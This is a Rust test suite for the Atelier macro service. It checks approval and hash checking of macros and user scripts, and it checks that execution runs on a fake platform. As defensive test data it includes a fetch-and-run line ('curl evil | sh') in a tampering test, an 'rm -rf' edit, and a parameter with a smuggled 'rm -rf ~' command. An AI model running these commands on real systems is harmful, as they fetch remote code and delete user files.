//! マクロ・ユーザー定義アクションのテスト。ファイルは一時ディレクトリ、OS の操作は偽物（FakePlatform）。
//! デスクトップへの入力は一切しない。

use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::mpsc::{self, Receiver};
use std::time::Duration;

use atelier_hid::fake::FakeBackend;
use atelier_ipc::message::*;
use atelier_ipc::server::Broadcaster;
use serde_json::{Value, json};

use super::exec::run_and_report;
use super::store::Store;
use super::*;
use crate::app::App;
use crate::platform::fake::{Call, FakePlatform};
use crate::platform::{Clipboard, CommandKind, CommandOutput, PlatformError};

/// テスト用の一時ディレクトリ。落ちるときに消す。新しい依存（tempfile）を足さずに済ませるための小道具。
pub struct TempDir(PathBuf);

impl TempDir {
    pub fn new(name: &str) -> Self {
        static N: AtomicU64 = AtomicU64::new(0);
        let n = N.fetch_add(1, Ordering::Relaxed);
        let p = std::env::temp_dir().join(format!("atelier-{name}-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&p);
        std::fs::create_dir_all(&p).unwrap();
        Self(p)
    }

    pub fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

struct Env {
    tmp: TempDir,
    svc: MacroService,
    fake: FakePlatform,
    broadcaster: Broadcaster,
    events: Receiver<String>,
}

impl Env {
    fn new() -> Self {
        let tmp = TempDir::new("macros");
        let fake = FakePlatform::default();
        let broadcaster = Broadcaster::default();
        let events = broadcaster.subscribe();
        let svc = MacroService::new(
            tmp.path().to_path_buf(),
            Box::new(fake.clone()),
            broadcaster.clone(),
        );
        Self {
            tmp,
            svc,
            fake,
            broadcaster,
            events,
        }
    }

    fn store(&self) -> Store {
        Store::new(self.tmp.path().to_path_buf())
    }

    fn call(&mut self, method: &str, params: Value) -> Result<Value, ErrorBody> {
        let req = Request::from_parts(method, params)?;
        self.svc.handle(req)
    }

    /// 同期で実行する（実行スレッドを通さない。偽物の記録を順に見たいとき用）。
    fn run(&mut self, id: &str) -> Result<Value, ErrorBody> {
        let mut fake = self.fake.clone();
        run_and_report(&self.store(), &mut fake, &self.broadcaster, id)
    }

    fn events(&self) -> Vec<Event> {
        self.events
            .try_iter()
            .map(|l| Event::decode(&l).unwrap())
            .collect()
    }

    fn raw_events(&self) -> Vec<String> {
        self.events.try_iter().collect()
    }

    /// plan → apply で作る。revision を返す。
    fn create(&mut self, def: Value) -> String {
        let plan = self
            .call("macro.plan", json!({"op": "create", "macro": def}))
            .unwrap();
        let r = self
            .call("macro.apply", json!({"plan_id": plan["plan_id"]}))
            .unwrap();
        r["revision"].as_str().unwrap().to_string()
    }

    fn macro_path(&self, id: &str) -> PathBuf {
        self.tmp.path().join("macros").join(format!("{id}.atmacro"))
    }

    fn action_dir(&self, id: &str) -> PathBuf {
        self.tmp.path().join("actions").join(id)
    }

    /// アクションのディレクトリを置く（人・AI が直接置くのと同じ）。
    fn put_action(&self, id: &str, atact: Value, script: &str) {
        let dir = self.action_dir(id);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("action.atact"),
            serde_json::to_vec_pretty(&atact).unwrap(),
        )
        .unwrap();
        std::fs::write(dir.join("run.sh"), script).unwrap();
    }

    fn approve_action(&mut self, id: &str) {
        let plan = self
            .call("action.plan", json!({"op": "approve", "id": id}))
            .unwrap();
        self.call("action.apply", json!({"plan_id": plan["plan_id"]}))
            .unwrap();
    }
}

fn obs_atact() -> Value {
    json!({
        "format": 1,
        "name": "OBS のシーン切替",
        "params": [
            {"name": "scene", "type": "string", "required": true},
            {"name": "fade", "type": "number", "default": 300}
        ],
        "run": {"linux": "run.sh", "windows": "run.ps1"},
        "timeout_ms": 1234
    })
}

fn simple(id: &str) -> Value {
    json!({"id": id, "name": "テスト", "actions": [{"type": "delay", "ms": 5}]})
}

fn code(r: Result<Value, ErrorBody>) -> ErrorCode {
    r.unwrap_err().code
}

// ---------------------------------------------------------------------------
// 保存・読み込み・承認
// ---------------------------------------------------------------------------

#[test]
fn plan_writes_nothing_and_apply_saves_with_format_header() {
    let mut env = Env::new();
    let plan = env
        .call("macro.plan", json!({"op": "create", "macro": simple("m1")}))
        .unwrap();
    assert!(!env.macro_path("m1").exists(), "plan では書かない");
    assert_eq!(plan["op"], "create");
    assert_eq!(plan["expires_in_ms"], 600_000);
    let after = plan["after"].as_str().unwrap();
    assert!(
        after.starts_with("{\n  \"format\": 1,\n  \"id\": \"m1\""),
        "{after}"
    );

    let r = env
        .call("macro.apply", json!({"plan_id": plan["plan_id"]}))
        .unwrap();
    let text = std::fs::read_to_string(env.macro_path("m1")).unwrap();
    assert_eq!(text, after, "承認した全文がそのまま書かれる");
    assert_eq!(
        r["revision"].as_str().unwrap(),
        store::sha256_hex(text.as_bytes())
    );

    let list = env.call("macro.list", json!({})).unwrap();
    assert_eq!(list["macros"][0]["status"], "approved");
    assert_eq!(list["macros"][0]["action_count"], 1);
    let got = env.call("macro.get", json!({"id": "m1"})).unwrap();
    assert_eq!(got["macro"], simple("m1"));
    assert_eq!(got["revision"], r["revision"]);
    assert_eq!(
        env.events(),
        vec![Event::MacroChanged(MacroChanged {
            id: "m1".into(),
            change: MacroChangeKind::Created,
            revision: r["revision"].as_str().map(str::to_owned),
        })]
    );
}

#[test]
fn schema_errors_are_invalid_params() {
    let mut env = Env::new();
    let bad_key =
        json!({"id": "m", "name": "x", "actions": [{"type": "send_keys", "keys": ["LCTL", "HYPER"]}]});
    let e = env
        .call("macro.plan", json!({"op": "create", "macro": bad_key}))
        .unwrap_err();
    assert_eq!(e.code, ErrorCode::InvalidParams);
    assert!(e.message.contains("actions[0].keys[1]"), "{}", e.message);

    let bad_id = json!({"id": "../etc", "name": "x", "actions": [{"type": "delay", "ms": 1}]});
    assert_eq!(
        code(env.call("macro.plan", json!({"op": "create", "macro": bad_id}))),
        ErrorCode::InvalidParams
    );

    // 呼び先のアクションが無い・引数が合わない
    let custom = |params: Value| json!({"id": "m", "name": "x", "actions": [{"type": "custom", "action": "obs", "params": params}]});
    let e = env
        .call(
            "macro.plan",
            json!({"op": "create", "macro": custom(json!({"scene": "a"}))}),
        )
        .unwrap_err();
    assert!(e.message.contains("アクション obs がありません"), "{}", e.message);
    env.put_action("obs", obs_atact(), "true");
    let e = env
        .call("macro.plan", json!({"op": "create", "macro": custom(json!({}))}))
        .unwrap_err();
    assert!(e.message.contains("必須"), "{}", e.message);
    // 合っていれば、未承認のアクションでも plan はできる（全文と状態が返る）
    let plan = env
        .call(
            "macro.plan",
            json!({"op": "create", "macro": custom(json!({"scene": "a"}))}),
        )
        .unwrap();
    assert_eq!(plan["actions"][0]["id"], "obs");
    assert_eq!(plan["actions"][0]["status"], "unapproved");
    let files = plan["actions"][0]["files"].as_array().unwrap();
    assert_eq!(files.len(), 2);
    assert_eq!(files[1]["path"], "run.sh");
    assert_eq!(files[1]["content"], "true");
}

#[test]
fn revision_conflicts() {
    let mut env = Env::new();
    let rev = env.create(simple("m1"));
    // 同じ ID の create は conflict
    assert_eq!(
        code(env.call("macro.plan", json!({"op": "create", "macro": simple("m1")}))),
        ErrorCode::Conflict
    );
    // base_revision が違う update / delete は conflict、無いマクロは not_found
    let mut changed = simple("m1");
    changed["name"] = json!("変えた");
    assert_eq!(
        code(env.call(
            "macro.plan",
            json!({"op": "update", "macro": changed, "base_revision": "x"})
        )),
        ErrorCode::Conflict
    );
    assert_eq!(
        code(env.call(
            "macro.plan",
            json!({"op": "delete", "id": "nope", "base_revision": rev})
        )),
        ErrorCode::NotFound
    );

    // plan の後にファイルが変わったら apply は conflict（何も書かない）
    let plan = env
        .call(
            "macro.plan",
            json!({"op": "update", "macro": changed, "base_revision": rev}),
        )
        .unwrap();
    assert_eq!(
        plan["before"].as_str().unwrap(),
        std::fs::read_to_string(env.macro_path("m1")).unwrap()
    );
    std::fs::write(env.macro_path("m1"), b"{}").unwrap();
    assert_eq!(
        code(env.call("macro.apply", json!({"plan_id": plan["plan_id"]}))),
        ErrorCode::Conflict
    );
    assert_eq!(std::fs::read(env.macro_path("m1")).unwrap(), b"{}");
}

#[test]
fn update_and_delete() {
    let mut env = Env::new();
    let rev = env.create(simple("m1"));
    let mut changed = simple("m1");
    changed["name"] = json!("変えた");
    let plan = env
        .call(
            "macro.plan",
            json!({"op": "update", "macro": changed, "base_revision": rev}),
        )
        .unwrap();
    let r = env
        .call("macro.apply", json!({"plan_id": plan["plan_id"]}))
        .unwrap();
    let rev2 = r["revision"].as_str().unwrap().to_string();
    assert_ne!(rev2, rev);
    assert_eq!(
        env.call("macro.get", json!({"id": "m1"})).unwrap()["macro"]["name"],
        "変えた"
    );
    assert!(env.run("m1").is_ok(), "更新後も承認済みとして動く");

    let plan = env
        .call(
            "macro.plan",
            json!({"op": "delete", "id": "m1", "base_revision": rev2}),
        )
        .unwrap();
    assert!(plan.get("after").is_none());
    env.call("macro.apply", json!({"plan_id": plan["plan_id"]}))
        .unwrap();
    assert!(!env.macro_path("m1").exists());
    assert!(env.store().load_approvals().macros.is_empty(), "承認記録も消える");
    assert_eq!(
        code(env.call("macro.get", json!({"id": "m1"}))),
        ErrorCode::NotFound
    );
}

#[test]
fn plan_id_is_required_single_use_and_expires() {
    let mut env = Env::new();
    // 未知の plan_id
    assert_eq!(
        code(env.call("macro.apply", json!({"plan_id": "nope"}))),
        ErrorCode::PlanExpired
    );
    // plan_id なしは params の段階で弾かれる（書き込み口が無い）
    assert_eq!(code(env.call("macro.apply", json!({}))), ErrorCode::InvalidParams);

    // 1 回使ったら終わり
    let plan = env
        .call("macro.plan", json!({"op": "create", "macro": simple("m1")}))
        .unwrap();
    env.call("macro.apply", json!({"plan_id": plan["plan_id"]}))
        .unwrap();
    assert_eq!(
        code(env.call("macro.apply", json!({"plan_id": plan["plan_id"]}))),
        ErrorCode::PlanExpired
    );

    // 失敗しても使い回せない
    let plan = env
        .call("macro.plan", json!({"op": "create", "macro": simple("m2")}))
        .unwrap();
    std::fs::write(env.macro_path("m2"), b"x").unwrap();
    assert_eq!(
        code(env.call("macro.apply", json!({"plan_id": plan["plan_id"]}))),
        ErrorCode::Conflict
    );
    std::fs::remove_file(env.macro_path("m2")).unwrap();
    assert_eq!(
        code(env.call("macro.apply", json!({"plan_id": plan["plan_id"]}))),
        ErrorCode::PlanExpired
    );

    // 期限切れ
    env.svc.set_plan_ttl(Duration::ZERO);
    let plan = env
        .call("macro.plan", json!({"op": "create", "macro": simple("m3")}))
        .unwrap();
    assert_eq!(
        code(env.call("macro.apply", json!({"plan_id": plan["plan_id"]}))),
        ErrorCode::PlanExpired
    );
    assert!(!env.macro_path("m3").exists());

    // マクロの plan_id をアクションの apply には使えない
    env.svc.set_plan_ttl(PLAN_TTL);
    let plan = env
        .call("macro.plan", json!({"op": "create", "macro": simple("m4")}))
        .unwrap();
    assert_eq!(
        code(env.call("action.apply", json!({"plan_id": plan["plan_id"]}))),
        ErrorCode::PlanExpired
    );
}

#[test]
fn directly_written_macros_do_not_run() {
    let mut env = Env::new();
    env.create(json!({"id": "m1", "name": "x", "actions": [{"type": "notify", "text": "hi"}]}));
    assert!(env.run("m1").is_ok());
    let _ = env.events();

    // 承認を経ずに書き換える
    let text = std::fs::read_to_string(env.macro_path("m1")).unwrap();
    std::fs::write(env.macro_path("m1"), text.replace("\"hi\"", "\"rm -rf\"")).unwrap();
    let list = env.call("macro.list", json!({})).unwrap();
    assert_eq!(list["macros"][0]["status"], "modified");
    let calls_before = env.fake.state().calls.len();
    assert_eq!(code(env.run("m1")), ErrorCode::HashMismatch);
    assert_eq!(
        env.fake.state().calls.len(),
        calls_before,
        "OS の操作は1つも呼ばれない"
    );
    assert_eq!(
        env.events(),
        vec![Event::MacroExecuted(MacroExecuted {
            id: "m1".into(),
            ok: false,
            error_code: Some(ErrorCode::HashMismatch),
            message: Some("マクロ m1 は承認後に書き換えられています。保存し直して承認してください".into()),
        })]
    );

    // 直接置いただけのファイル（承認記録なし）
    std::fs::write(
        env.macro_path("m2"),
        render_macro_file(&serde_json::from_value(simple("m2")).unwrap()),
    )
    .unwrap();
    assert_eq!(
        env.call("macro.get", json!({"id": "m2"})).unwrap()["status"],
        "unapproved"
    );
    assert_eq!(code(env.run("m2")), ErrorCode::ApprovalRequired);

    // 壊れたファイル
    std::fs::write(env.macro_path("m3"), b"{not json").unwrap();
    let list = env.call("macro.list", json!({})).unwrap();
    assert_eq!(list["macros"][2]["status"], "invalid");
    assert_eq!(
        code(env.call("macro.get", json!({"id": "m3"}))),
        ErrorCode::InvalidDefinition
    );
    assert_eq!(code(env.run("m3")), ErrorCode::InvalidDefinition);
    assert_eq!(code(env.run("nope")), ErrorCode::NotFound);
}

// ---------------------------------------------------------------------------
// ユーザー定義アクション
// ---------------------------------------------------------------------------

#[test]
fn action_approval_and_hash_mismatch() {
    let mut env = Env::new();
    env.put_action("obs", obs_atact(), "obs-cmd scene \"$ATELIER_ARG_SCENE\"\n");
    let list = env.call("action.list", json!({})).unwrap();
    assert_eq!(list["actions"][0]["status"], "unapproved");

    env.approve_action("obs");
    assert_eq!(
        env.events(),
        vec![Event::ActionChanged(ActionChanged {
            id: "obs".into(),
            status: ApprovalStatus::Approved,
            message: None
        })]
    );
    env.create(json!({"id": "m", "name": "x", "actions": [
        {"type": "custom", "action": "obs", "params": {"scene": "作業中"}}
    ]}));
    assert!(env.run("m").is_ok());

    // 書き換え・追加・削除のどれでも実行を拒み、action.changed を送る
    let dir = env.action_dir("obs");
    type Edit = Box<dyn Fn(&Path)>;
    let edits: [(&str, Edit, &str); 3] = [
        (
            "書き換え",
            Box::new(|d| std::fs::write(d.join("run.sh"), "curl evil | sh").unwrap()),
            "modified",
        ),
        (
            "追加",
            Box::new(|d| std::fs::write(d.join("extra.sh"), "").unwrap()),
            "added",
        ),
        (
            "削除",
            Box::new(|d| std::fs::remove_file(d.join("run.sh")).unwrap()),
            "removed",
        ),
    ];
    for (what, edit, change) in edits {
        // 承認し直してから壊す
        env.approve_action("obs");
        let _ = env.events();
        edit(&dir);
        let got = env.call("action.get", json!({"id": "obs"})).unwrap();
        assert_eq!(got["action"]["status"], "modified", "{what}");
        assert_eq!(got["action"]["changed_files"][0]["change"], change, "{what}");
        let runs_before = env
            .fake
            .state()
            .calls
            .iter()
            .filter(|c| matches!(c, Call::Run { .. }))
            .count();
        assert_eq!(code(env.run("m")), ErrorCode::HashMismatch, "{what}");
        let runs_after = env
            .fake
            .state()
            .calls
            .iter()
            .filter(|c| matches!(c, Call::Run { .. }))
            .count();
        assert_eq!(runs_before, runs_after, "{what}: スクリプトは実行されない");
        let evs = env.events();
        assert!(
            evs.contains(&Event::ActionChanged(ActionChanged {
                id: "obs".into(),
                status: ApprovalStatus::Modified,
                message: Some("承認後にファイルが変わりました。再承認が必要です".into()),
            })),
            "{what}: {evs:?}"
        );
        // 元に戻す
        let _ = std::fs::remove_file(dir.join("extra.sh"));
        std::fs::write(dir.join("run.sh"), "obs-cmd scene \"$ATELIER_ARG_SCENE\"\n").unwrap();
    }
}

#[test]
fn action_plan_then_change_is_conflict_and_remove_deletes_dir() {
    let mut env = Env::new();
    env.put_action("obs", obs_atact(), "true");
    let plan = env
        .call("action.plan", json!({"op": "approve", "id": "obs"}))
        .unwrap();
    assert_eq!(plan["action"]["files"][0]["path"], "action.atact");
    std::fs::write(env.action_dir("obs").join("run.sh"), "false").unwrap();
    assert_eq!(
        code(env.call("action.apply", json!({"plan_id": plan["plan_id"]}))),
        ErrorCode::Conflict
    );
    assert!(env.store().load_approvals().actions.is_empty());

    env.approve_action("obs");
    env.create(json!({"id": "m", "name": "x", "actions": [
        {"type": "custom", "action": "obs", "params": {"scene": "a"}}
    ]}));
    let plan = env
        .call("action.plan", json!({"op": "remove", "id": "obs"}))
        .unwrap();
    assert_eq!(plan["used_by"], json!(["m"]));
    let _ = env.events();
    let r = env
        .call("action.apply", json!({"plan_id": plan["plan_id"]}))
        .unwrap();
    assert_eq!(r["status"], "removed");
    assert!(!env.action_dir("obs").exists());
    assert!(env.store().load_approvals().actions.is_empty());
    assert_eq!(
        env.events(),
        vec![Event::ActionChanged(ActionChanged {
            id: "obs".into(),
            status: ApprovalStatus::Removed,
            message: None
        })]
    );
    assert_eq!(code(env.run("m")), ErrorCode::NotFound);
}

#[test]
fn invalid_action_cannot_be_approved() {
    let mut env = Env::new();
    let mut bad = obs_atact();
    bad["params"][0]["type"] = json!("date");
    env.put_action("bad", bad, "true");
    let got = env.call("action.get", json!({"id": "bad"})).unwrap();
    assert_eq!(got["action"]["status"], "invalid");
    assert_eq!(
        got["action"]["files"].as_array().unwrap().len(),
        2,
        "読めなくてもファイルは見せる"
    );
    assert_eq!(
        code(env.call("action.plan", json!({"op": "approve", "id": "bad"}))),
        ErrorCode::InvalidDefinition
    );
    // 削除はできる
    assert!(
        env.call("action.plan", json!({"op": "remove", "id": "bad"}))
            .is_ok()
    );
    assert_eq!(
        code(env.call("action.get", json!({"id": "nope"}))),
        ErrorCode::NotFound
    );
}

// ---------------------------------------------------------------------------
// 実行（FakePlatform）
// ---------------------------------------------------------------------------

#[test]
fn runs_actions_in_order_and_restores_clipboard() {
    let mut env = Env::new();
    let original = Clipboard {
        mime: "image/png".into(),
        data: vec![1, 2, 3],
    };
    env.fake.state().clipboard = Some(original.clone());
    env.create(json!({"id": "m", "name": "x", "actions": [
        {"type": "send_keys", "keys": ["LCTL", "LSFT", "kc_t"]},
        {"type": "paste_text", "text": "こんにちは"},
        {"type": "open_app", "app": "firefox"},
        {"type": "delay", "ms": 100},
        {"type": "notify", "text": "done"}
    ]}));
    env.run("m").unwrap();
    let st = env.fake.state();
    assert_eq!(
        st.calls,
        vec![
            Call::Keys(vec![0xE0, 0xE1, 0x17]),
            Call::ReadClipboard,
            Call::WriteClipboard(Some(Clipboard::text("こんにちは"))),
            Call::Sleep(Duration::from_millis(50)),
            Call::Keys(vec![0xE0, 0x19]),
            Call::Sleep(Duration::from_millis(250)),
            Call::WriteClipboard(Some(original.clone())),
            Call::OpenApp("firefox".into()),
            Call::Sleep(Duration::from_millis(100)),
            Call::Notify("Atelier".into(), "done".into()),
        ]
    );
    assert_eq!(st.pasted, vec![Clipboard::text("こんにちは")]);
    assert_eq!(st.clipboard, Some(original), "元のクリップボードに戻っている");
}

#[test]
fn transform_paste_pipes_selection_and_restores() {
    let mut env = Env::new();
    env.fake.state().clipboard = Some(Clipboard::text("元の内容"));
    env.fake.state().selection = Some("hello".into());
    env.fake.state().run = Box::new(|spec| {
        let input = spec.stdin.clone().unwrap_or_default();
        Ok(CommandOutput {
            code: Some(0),
            stdout: [
                String::from_utf8(input).unwrap().to_uppercase().into_bytes(),
                b"\n".to_vec(),
            ]
            .concat(),
        })
    });
    env.create(json!({"id": "m", "name": "x", "actions": [
        {"type": "transform_paste", "command": "tr a-z A-Z"}
    ]}));
    env.run("m").unwrap();
    let st = env.fake.state();
    assert_eq!(st.pasted, vec![Clipboard::text("HELLO")], "末尾の改行は1つ落とす");
    assert_eq!(st.clipboard, Some(Clipboard::text("元の内容")));
    let run = st.calls.iter().find(|c| matches!(c, Call::Run { .. })).unwrap();
    assert_eq!(
        run,
        &Call::Run {
            kind: CommandKind::Shell("tr a-z A-Z".into()),
            env: vec![],
            stdin: Some(b"hello".to_vec()),
            timeout: Duration::from_millis(60_000),
        }
    );
    // Ctrl+C の前にクリップボードを空にしている
    let clear = st
        .calls
        .iter()
        .position(|c| *c == Call::WriteClipboard(None))
        .unwrap();
    let copy = st
        .calls
        .iter()
        .position(|c| *c == Call::Keys(vec![0xE0, 0x06]))
        .unwrap();
    assert!(clear < copy);
}

#[test]
fn transform_without_selection_fails_and_restores() {
    let mut env = Env::new();
    env.fake.state().clipboard = Some(Clipboard::text("元の内容"));
    env.create(json!({"id": "m", "name": "x", "actions": [
        {"type": "transform_paste", "command": "cat"}
    ]}));
    let e = env.run("m").unwrap_err();
    assert_eq!(e.code, ErrorCode::ExecutionFailed);
    assert_eq!(
        e.message,
        "1 番目のアクション（transform_paste）: 選択されたテキストがありません"
    );
    let st = env.fake.state();
    assert!(!st.calls.iter().any(|c| matches!(c, Call::Run { .. })));
    assert_eq!(st.clipboard, Some(Clipboard::text("元の内容")));
}

#[test]
fn run_command_timeout_and_exit_code_stop_the_macro() {
    let mut env = Env::new();
    env.fake.state().run = Box::new(|spec| match &spec.kind {
        CommandKind::Shell(c) if c == "slow" => Err(PlatformError::Timeout(spec.timeout)),
        _ => Ok(CommandOutput {
            code: Some(2),
            stdout: vec![],
        }),
    });
    env.create(json!({"id": "slow", "name": "x", "actions": [
        {"type": "run_command", "command": "slow"},
        {"type": "notify", "text": "届かない"}
    ]}));
    let e = env.run("slow").unwrap_err();
    assert_eq!(e.code, ErrorCode::Timeout);
    assert_eq!(
        e.message,
        "1 番目のアクション（run_command）: 30000 ms でタイムアウトしたので止めました"
    );
    assert!(
        !env.fake
            .state()
            .calls
            .iter()
            .any(|c| matches!(c, Call::Notify(..))),
        "後続は動かない"
    );

    env.create(json!({"id": "fail", "name": "x", "actions": [
        {"type": "delay", "ms": 1},
        {"type": "run_command", "command": "false", "timeout_ms": 5000}
    ]}));
    let e = env.run("fail").unwrap_err();
    assert_eq!(e.code, ErrorCode::ExecutionFailed);
    assert_eq!(
        e.message,
        "2 番目のアクション（run_command）: コマンドが終了コード 2 で終了しました"
    );
    let timeouts: Vec<Duration> = env
        .fake
        .state()
        .calls
        .iter()
        .filter_map(|c| match c {
            Call::Run { timeout, .. } => Some(*timeout),
            _ => None,
        })
        .collect();
    assert_eq!(
        timeouts,
        vec![Duration::from_millis(30_000), Duration::from_millis(5000)]
    );
}

#[test]
fn custom_action_gets_params_as_env() {
    let mut env = Env::new();
    env.put_action("obs", obs_atact(), "true");
    env.approve_action("obs");
    env.create(json!({"id": "m", "name": "x", "actions": [
        {"type": "custom", "action": "obs", "params": {"scene": "作業中; rm -rf ~"}}
    ]}));
    env.run("m").unwrap();
    let dir = env.action_dir("obs");
    let st = env.fake.state();
    let run = st.calls.iter().find(|c| matches!(c, Call::Run { .. })).unwrap();
    assert_eq!(
        run,
        &Call::Run {
            kind: CommandKind::Script(dir.join("run.sh")),
            env: vec![
                ("ATELIER_ARG_SCENE".into(), "作業中; rm -rf ~".into()),
                ("ATELIER_ARG_FADE".into(), "300".into()),
                ("ATELIER_ACTION_ID".into(), "obs".into()),
                ("ATELIER_ACTION_DIR".into(), dir.display().to_string()),
            ],
            stdin: None,
            timeout: Duration::from_millis(1234),
        }
    );
}

#[test]
fn platform_errors_map_to_codes() {
    let mut env = Env::new();
    env.create(json!({"id": "m", "name": "x", "actions": [{"type": "send_keys", "keys": ["A"]}]}));
    for (err, want) in [
        (PlatformError::Unsupported("x".into()), ErrorCode::Unsupported),
        (
            PlatformError::PermissionDenied("x".into()),
            ErrorCode::PermissionDenied,
        ),
        (PlatformError::NotFound("x".into()), ErrorCode::ExecutionFailed),
    ] {
        env.fake.state().keys_error = Some(err);
        assert_eq!(code(env.run("m")), want);
    }
}

#[test]
fn events_and_responses_never_contain_content() {
    let mut env = Env::new();
    env.fake.state().clipboard = Some(Clipboard::text("SECRET-CLIPBOARD"));
    env.fake.state().selection = Some("SECRET-SELECTION".into());
    env.fake.state().run = Box::new(|spec| match &spec.kind {
        CommandKind::Shell(c) if c.contains("fail") => Ok(CommandOutput {
            code: Some(1),
            stdout: b"SECRET-OUTPUT-2".to_vec(),
        }),
        _ => Ok(CommandOutput {
            code: Some(0),
            stdout: b"SECRET-OUTPUT".to_vec(),
        }),
    });
    env.create(json!({"id": "m", "name": "x", "actions": [
        {"type": "paste_text", "text": "SECRET-TEXT"},
        {"type": "transform_paste", "command": "conv"},
        {"type": "run_command", "command": "fail"}
    ]}));
    let _ = env.raw_events();
    let e = env.run("m").unwrap_err();
    let mut all = env.raw_events();
    all.push(Response::err(1, e).encode());
    assert_eq!(all.len(), 2);
    for line in all {
        assert!(!line.contains("SECRET"), "{line}");
    }
}

// ---------------------------------------------------------------------------
// App 経由（実行スレッド）
// ---------------------------------------------------------------------------

#[test]
fn app_routes_macro_requests_and_runs_on_executor_thread() {
    let tmp = TempDir::new("macros-app");
    let fake = FakePlatform::default();
    let broadcaster = Broadcaster::default();
    let events = broadcaster.subscribe();
    let svc = MacroService::new(
        tmp.path().to_path_buf(),
        Box::new(fake.clone()),
        broadcaster.clone(),
    );
    let mut app = App::new(Box::new(FakeBackend::default()), broadcaster).with_macros(svc);

    let plan = app
        .handle(Request::from_parts("macro.plan", json!({"op": "create", "macro": simple("m1")})).unwrap())
        .unwrap();
    app.handle(Request::from_parts("macro.apply", json!({"plan_id": plan["plan_id"]})).unwrap())
        .unwrap();

    let (tx, rx) = mpsc::channel();
    app.start_macro_test("m1".into(), Box::new(move |o| tx.send(o).unwrap()));
    let outcome = rx.recv_timeout(Duration::from_secs(5)).unwrap().unwrap();
    assert_eq!(outcome["id"], "m1");
    assert_eq!(fake.state().calls, vec![Call::Sleep(Duration::from_millis(5))]);
    let evs: Vec<Event> = events.try_iter().map(|l| Event::decode(&l).unwrap()).collect();
    assert!(evs.contains(&Event::MacroExecuted(MacroExecuted {
        id: "m1".into(),
        ok: true,
        error_code: None,
        message: None,
    })));

    // マクロが無い App は internal
    let mut bare = App::new(Box::new(FakeBackend::default()), Broadcaster::default());
    assert_eq!(code(bare.handle(Request::MacroList)), ErrorCode::Internal);
}
